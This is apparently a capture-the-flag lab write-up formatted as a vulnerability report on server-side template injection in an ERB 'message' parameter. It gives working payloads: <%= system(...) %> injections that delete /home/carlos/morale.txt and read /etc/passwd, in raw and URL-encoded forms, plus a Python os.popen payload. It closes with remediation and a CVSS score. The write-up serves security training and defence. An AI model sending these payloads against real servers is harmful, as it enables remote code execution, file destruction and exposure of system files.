# <span style="color:#1a365d;">Title: Server-Side Template Injection in Dynamic Notification Allowing Code Execution</span>

## <span style="color:#2b6cb0;">Description</span>
The application is vulnerable to Server-Side Template Injection (SSTI) in the message parameter. User input is directly concatenated into a backend ERB (Ruby) template context rather than being handled as variable data. This allows an attacker to inject template instructions to execute arbitrary code on the server.

The application evaluates the input within an ERB template context:

"Hello, " + message

By submitting ERB directives, the attacker executes Ruby system calls.

## <span style="color:#2b6cb0;">Steps to Exploit</span>
1. Identify a GET parameter reflected in a page response (e.g. message).
2. Test for ERB evaluation by entering <%= 7*7 %> in the parameter.
3. Observe that the page renders 49, indicating active evaluation.
4. Construct a command payload to delete the target file: <%= system("rm /home/carlos/morale.txt") %>
5. URL-encode the payload: %3c%25%3d+system(%22rm+/home/carlos/morale.txt%22)+%25%3e
6. Send the request and verify execution.

## <span style="color:#2b6cb0;">Proof of Concept</span>
The first post returns an error:



![img](images/Lab_07_SSTI_Basic/2.png)


This is generated with a GET request which controls the displayed message:



![img](images/Lab_07_SSTI_Basic/3.png)


I tried to send the URL-encoded version of this payload from the examples:

```
<%
                import os
                x=os.popen('id').read()
                %>
                ${x}
```

```
GET /?message=%3c%25%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%69%6d%70%6f%72%74%20%6f%73%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%78%3d%6f%73%2e%70%6f%70%65%6e%28%27%69%64%27%29%2e%72%65%61%64%28%29%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%25%3e%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%24%7b%78%7d
```

And generated the following error:



![img](images/Lab_07_SSTI_Basic/4.png)


We can find information about SSTI in Erb in this [Trustedsec blog](https://www.trustedsec.com/blog/rubyerb-template-injection/):

```
GET /?message=<%=+4*4+%>
```



![img](images/Lab_07_SSTI_Basic/5.png)


It is possible to execute code with a payload like this:

```
GET /?message=<%=+system('cat+/etc/passwd')+%>

GET /?message=<%=+system('rm+/home/carlos/morale.txt')+%>
```







![img](images/Lab_07_SSTI_Basic/6.png)
![img](images/Lab_07_SSTI_Basic/7.png)


## <span style="color:#2b6cb0;">Impact</span>
• Full Remote Code Execution (RCE) on the server.
• Exposure of backend source code and server configurations.
• Control over application resources.

## <span style="color:#2b6cb0;">Mitigation / Remediation</span>
1. Do not dynamically construct templates by concatenating user inputs.
2. Use pre-defined, static template designs and pass user input variables as parameters.
3. Run the template engine under strict sandboxed restrictions.


## <span style="color:#2b6cb0;">CVSS Score</span>
CVSS v3.1 Score: 9.8 (Critical)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H

## <span style="color:#2b6cb0;">CVSS Justification</span>
Attack Vector: Network (Exploitable remotely through a web request)
Attack Complexity: Low (No special conditions required)
Privileges Required: None (Attacker does not need Authentication)
User Interaction: None (No user action required)
Scope: Unchanged (Impact remains within the application)
Confidentiality Impact: High (Full access to files and configurations)
Integrity Impact: High (Ability to modify and delete files)
Availability Impact: High (Ability to stop services or delete code)
